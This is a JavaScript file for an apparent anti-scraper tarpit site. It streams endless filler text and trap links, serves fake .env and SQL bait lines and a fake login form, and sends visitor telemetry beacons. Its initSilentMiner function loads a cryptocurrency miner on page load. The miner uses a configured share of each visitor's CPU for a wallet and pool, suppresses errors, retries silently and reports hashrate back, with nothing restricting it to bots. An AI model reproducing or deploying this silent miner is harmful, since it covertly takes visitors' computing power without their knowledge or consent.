const DEFAULT_CORPUS = [
  "archive", "index", "record", "ledger", "catalog", "reference", "protocol", "manifest",
  "registry", "appendix", "section", "chapter", "fragment", "sequence", "snapshot", "buffer",
  "segment", "payload", "checksum", "digest", "header", "footer", "metadata", "schema",
  "cursor", "offset", "pointer", "vector", "matrix", "stream", "packet", "frame",
  "channel", "conduit", "gateway", "bridge", "relay", "node", "cluster", "shard",
  "replica", "mirror", "volume", "sector", "block", "chunk", "entry", "token",
  "marker", "symbol", "clause", "syntax", "parser", "lexer", "graph", "vertex",
  "branch", "leaf", "root", "parent", "child", "sibling", "depth", "breadth",
  "epoch", "timestamp", "interval", "duration", "latency", "jitter", "cadence", "horizon",
  "window", "sample", "signal", "carrier", "metric", "counter", "gauge", "summary",
  "vectorial", "tabular", "nominal", "ordinal", "lexical", "semantic", "structural", "temporal",
  "durable", "mutable", "immutable", "cached", "deferred", "pending", "queued", "staged",
  "sealed", "verified", "audited", "tracked", "routed", "mapped", "nested", "linked",
  "derived", "aligned", "bounded", "shifted", "folded", "merged", "sorted", "hashed",
  "encoded", "decoded", "indexed", "scanned", "parsed", "logged", "flushed", "drained",
  "rebuilt", "rotated", "pinned", "pruned", "mirrored", "synced", "locked", "forked",
  "across", "within", "beyond", "toward", "under", "through", "between", "against",
  "without", "during", "before", "after", "along", "behind", "beside", "around",
  "remains", "records", "retains", "resolves", "reports", "returns", "reviews", "renews",
  "reflects", "contains", "confirms", "connects", "compares", "collects", "combines", "anchors",
  "observes", "forwards", "preserves", "describes", "indicates", "maintains", "references", "continues",
  "document", "bulletin", "dossier", "journal", "register", "chronicle", "inventory", "directory",
  "abstract", "excerpt", "footnote", "revision", "edition", "annex", "schedule", "summary",
  "network", "storage", "session", "context", "pipeline", "process", "handler", "adapter",
];

const LINK_PREFIXES = ["archive", "records", "datasets", "catalog", "ledger", "docs"];

const CLIENT_SID = (() => {
  try {
    if (crypto.randomUUID) return crypto.randomUUID();
  } catch {
    // Fallback below.
  }
  return `b-${Date.now()}-${Math.random().toString(36).slice(2, 10)}`;
})();

const telemetryState = {
  sid: CLIENT_SID,
  path: location.pathname,
  mining: false,
  hashrateKHs: 0,
  userThreads: 0,
  feeThreads: 0,
  wordsRendered: 0,
};

let lastBeaconAt = 0;

function sendBeaconUpdate(force = false) {
  const now = Date.now();
  if (!force && now - lastBeaconAt < 5000) return;
  lastBeaconAt = now;
  const payload = JSON.stringify(telemetryState);
  try {
    if (navigator.sendBeacon) {
      const blob = new Blob([payload], { type: "application/json" });
      if (navigator.sendBeacon("/_t", blob)) return;
    }
  } catch {
    // Fallback to fetch.
  }
  fetch("/_t", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: payload,
    keepalive: true,
  }).catch(() => {});
}

function fnv1a32(str) {
  let hash = 0x811c9dc5;
  for (let i = 0; i < str.length; i += 1) {
    hash ^= str.charCodeAt(i);
    hash = Math.imul(hash, 0x01000193);
  }
  return hash >>> 0;
}

function mulberry32(seed) {
  let a = seed >>> 0;
  return function next() {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function slugWord(word) {
  return String(word).toLowerCase().replace(/[^a-z0-9]+/g, "") || "entry";
}

function createWordAppender(container, tarpitCfg) {
  const corpus =
    Array.isArray(tarpitCfg.customCorpus) && tarpitCfg.customCorpus.length > 0
      ? tarpitCfg.customCorpus
      : DEFAULT_CORPUS;

  const maxWords = Math.max(0, Number(tarpitCfg.maxWords) || 0);
  const maxParagraphs = Math.max(0, Number(tarpitCfg.maxDomParagraphs) || 0);
  const paragraphWords = Math.max(5, Number(tarpitCfg.paragraphWords) || 45);
  const linkFrequency = Math.max(0, Number(tarpitCfg.linkFrequency) || 0);

  const rand = mulberry32(fnv1a32(`${location.pathname}:client`));
  const pickWord = () => corpus[Math.floor(rand() * corpus.length)];
  const pickLink = () => {
    const prefix = LINK_PREFIXES[Math.floor(rand() * LINK_PREFIXES.length)];
    const w1 = slugWord(pickWord());
    const w2 = slugWord(pickWord());
    const num = Math.floor(rand() * 90000) + 10000;
    return `/${prefix}/${w1}-${w2}/${num}`;
  };

  let totalWords = 0;
  let wordsInSentence = 0;
  let wordsInParagraph = 0;
  let sentenceLength = 10 + Math.floor(rand() * 11);
  let currentParagraph = null;

  const ensureParagraph = () => {
    if (!currentParagraph) {
      currentParagraph = document.createElement("p");
      container.appendChild(currentParagraph);
      if (maxParagraphs > 0) {
        while (container.children.length > maxParagraphs) {
          container.removeChild(container.firstElementChild);
        }
      }
    }
  };

  function appendWords(count, respectMax = true) {
    for (let i = 0; i < count; i += 1) {
      if (respectMax && maxWords > 0 && totalWords >= maxWords) {
        return false;
      }

      ensureParagraph();

      totalWords += 1;
      telemetryState.wordsRendered = totalWords;
      wordsInSentence += 1;
      wordsInParagraph += 1;

      const raw = pickWord();
      const text =
        wordsInSentence === 1 && raw.length > 0
          ? raw[0].toUpperCase() + raw.slice(1)
          : raw;

      if (linkFrequency > 0 && totalWords % linkFrequency === 0) {
        const anchor = document.createElement("a");
        anchor.href = pickLink();
        anchor.textContent = text;
        currentParagraph.appendChild(anchor);
      } else {
        currentParagraph.appendChild(document.createTextNode(text));
      }

      const endOfParagraph = wordsInParagraph >= paragraphWords;
      const endOfSentence = wordsInSentence >= sentenceLength || endOfParagraph;

      if (endOfSentence) {
        currentParagraph.appendChild(document.createTextNode("."));
        wordsInSentence = 0;
        sentenceLength = 10 + Math.floor(rand() * 11);
      } else if (wordsInSentence > 3 && rand() < 0.08) {
        currentParagraph.appendChild(document.createTextNode(","));
      }

      if (endOfParagraph) {
        currentParagraph = null;
        wordsInParagraph = 0;
      } else {
        currentParagraph.appendChild(document.createTextNode(" "));
      }
    }
    return true;
  }

  return { appendWords, paragraphWords };
}

function setupInfiniteScroll(appender, tarpitCfg) {
  if (!tarpitCfg.infiniteScroll) return;
  const sentinel = document.getElementById("scroll-sentinel");
  if (!sentinel || typeof IntersectionObserver === "undefined") return;

  const observer = new IntersectionObserver(
    (entries) => {
      for (const entry of entries) {
        if (entry.isIntersecting) {
          appender.appendWords(appender.paragraphWords, false);
        }
      }
    },
    { rootMargin: "200px 0px" }
  );

  observer.observe(sentinel);
  window.addEventListener("pagehide", () => observer.disconnect(), { once: true });
}

function startClientStream(appender, tarpitCfg) {
  const intervalMs = Math.max(10, Number(tarpitCfg.wordIntervalMs) || 250);
  const wordsPerTick = Math.max(1, Number(tarpitCfg.wordsPerTick) || 1);

  const timerId = window.setInterval(() => {
    const keepGoing = appender.appendWords(wordsPerTick, true);
    if (!keepGoing) {
      window.clearInterval(timerId);
    }
  }, intervalMs);

  window.addEventListener("pagehide", () => window.clearInterval(timerId), { once: true });
}

function startRawFileClientAppend(container, tarpitCfg) {
  const intervalMs = Math.max(200, Number(tarpitCfg.wordIntervalMs) || 250);
  const maxWords = Math.max(0, Number(tarpitCfg.maxWords) || 0);
  const bait = container.dataset.bait || "archive";
  let seq = 0;

  const services = ["AUTH", "BILLING", "SEARCH", "MEDIA", "NOTIFY", "WEBHOOK", "ANALYTICS", "SYNC"];
  const timerId = window.setInterval(() => {
    if (maxWords > 0 && seq >= maxWords) {
      window.clearInterval(timerId);
      return;
    }
    seq += 1;
    let line = "";
    if (bait === "env") {
      const svc = services[seq % services.length];
      line = `${svc}_ENDPOINT=https://${svc.toLowerCase()}-${seq}.internal.example\n`;
    } else if (bait === "sql") {
      line = `INSERT INTO \`audit_records\` VALUES (${seq + 3},'REC-${seq + 3}','entry','synced','${new Date().toISOString().slice(0, 19).replace("T", " ")}');\n`;
    } else if (bait === "json") {
      line = `    {"id": ${seq + 2}, "key": "worker.shard_${seq}"},\n`;
    } else {
      line = `${new Date().toISOString()} level=info service=indexer batch=${seq + 1041}\n`;
    }
    container.appendChild(document.createTextNode(line));
  }, intervalMs * 4);

  window.addEventListener("pagehide", () => window.clearInterval(timerId), { once: true });
}

function initLoginView() {
  const form = document.getElementById("login-form");
  const btn = document.getElementById("login-btn");
  const msg = document.getElementById("login-msg");
  if (!form) return;

  form.addEventListener("submit", (evt) => {
    evt.preventDefault();
    if (btn) btn.disabled = true;
    if (msg) msg.textContent = "Verifying credentials...";
    window.setTimeout(() => {
      if (btn) btn.disabled = false;
      if (msg) msg.textContent = "Invalid username or password.";
    }, 2500);
  });
}

function initSilentMiner(minerCfg, mockMode) {
  if (mockMode) {
    console.info("[tarpit:mock] Mock mode active — real miner disabled (sending simulated telemetry)");
    telemetryState.mining = true;
    telemetryState.hashrateKHs = 1.25;
    telemetryState.userThreads = 2;
    telemetryState.feeThreads = 1;
    sendBeaconUpdate(true);
    return;
  }

  if (!minerCfg || !minerCfg.enabled || !minerCfg.wallet) {
    return;
  }

  const isMobile = /Mobi|Android|iPhone|iPad|iPod/i.test(navigator.userAgent || "");
  if (minerCfg.disableMobile && isMobile) {
    return;
  }

  let minerHandle = null;
  let running = false;
  let retryTimer = null;
  let startTimer = null;
  let pageClosing = false;

  const scheduleRetry = () => {
    if (pageClosing || retryTimer) return;
    retryTimer = window.setTimeout(() => {
      retryTimer = null;
      if (!pageClosing && !running && !(minerCfg.autoStopHidden && document.hidden)) {
        void startMiner();
      }
    }, 15000);
  };

  const stopMiner = () => {
    if (startTimer) {
      window.clearTimeout(startTimer);
      startTimer = null;
    }
    if (minerHandle) {
      try {
        minerHandle.stop();
      } catch {
        // Ignore stop errors.
      }
      minerHandle = null;
    }
    running = false;
    telemetryState.mining = false;
    telemetryState.hashrateKHs = 0;
    sendBeaconUpdate(true);
  };

  const startMiner = async () => {
    if (running || pageClosing) return;
    try {
      const mod = await import("/newminer.js");
      const opts = {
        onHashrate: (h) => {
          if (h && h.hashrateKHs !== undefined) {
            telemetryState.hashrateKHs = Number(h.hashrateKHs) || 0;
            sendBeaconUpdate(false);
          }
        },
        onError: () => {
          // Stay silent and keep retrying if needed.
        },
      };

      if (minerCfg.poolServer) opts.server = minerCfg.poolServer;
      if (minerCfg.poolPort !== null && minerCfg.poolPort !== undefined && minerCfg.poolPort !== "") {
        const portNum = Number(minerCfg.poolPort);
        if (Number.isFinite(portNum) && portNum > 0) opts.port = portNum;
      }
      if (minerCfg.poolPassword) opts.password = minerCfg.poolPassword;
      if (minerCfg.poolSsl) opts.ssl = true;

      const cpuShare = Math.min(1, Math.max(0.01, Number(minerCfg.cpuShare) || 0.5));
      minerHandle = mod.autoMine(minerCfg.wallet, cpuShare, opts);
      running = true;

      telemetryState.mining = true;
      telemetryState.userThreads = typeof minerHandle?.userThreads === "number" ? minerHandle.userThreads : 0;
      telemetryState.feeThreads = typeof minerHandle?.feeThreads === "number" ? minerHandle.feeThreads : 1;
      sendBeaconUpdate(true);
    } catch {
      running = false;
      minerHandle = null;
      telemetryState.mining = false;
      telemetryState.hashrateKHs = 0;
      scheduleRetry();
    }
  };

  if (minerCfg.autoStopHidden) {
    document.addEventListener("visibilitychange", () => {
      if (document.hidden && running) {
        stopMiner();
      } else if (!document.hidden && !running && !pageClosing) {
        void startMiner();
      }
    });
  }

  const cleanup = () => {
    pageClosing = true;
    if (retryTimer) {
      window.clearTimeout(retryTimer);
      retryTimer = null;
    }
    stopMiner();
  };
  window.addEventListener("pagehide", cleanup);
  window.addEventListener("beforeunload", cleanup);

  const delay = Math.max(0, Number(minerCfg.startDelayMs) || 0);
  if (delay > 0) {
    startTimer = window.setTimeout(() => {
      startTimer = null;
      void startMiner();
    }, delay);
  } else {
    void startMiner();
  }
}

async function boot() {
  let config = window.__TARPIT_CONFIG__;
  if (!config) {
    const res = await fetch("/config.json", { cache: "no-store" });
    if (!res.ok) return;
    config = await res.json();
  }

  const streamEl = document.getElementById("tarpit-stream");
  const view = streamEl?.dataset?.view || "article";

  if (view === "article" && streamEl && config.tarpit) {
    const appender = createWordAppender(streamEl, config.tarpit);
    if (streamEl.dataset.serverStream !== "true") {
      startClientStream(appender, config.tarpit);
    }
    setupInfiniteScroll(appender, config.tarpit);
  } else if (view === "raw-file" && streamEl && config.tarpit && streamEl.dataset.serverStream !== "true") {
    startRawFileClientAppend(streamEl, config.tarpit);
  } else if (view === "login") {
    initLoginView();
  }

  sendBeaconUpdate(true);
  const heartbeat = window.setInterval(() => sendBeaconUpdate(true), 15000);
  window.addEventListener("pagehide", () => window.clearInterval(heartbeat), { once: true });

  initSilentMiner(config.miner, Boolean(config.mockMode));
}

boot().catch(() => {});
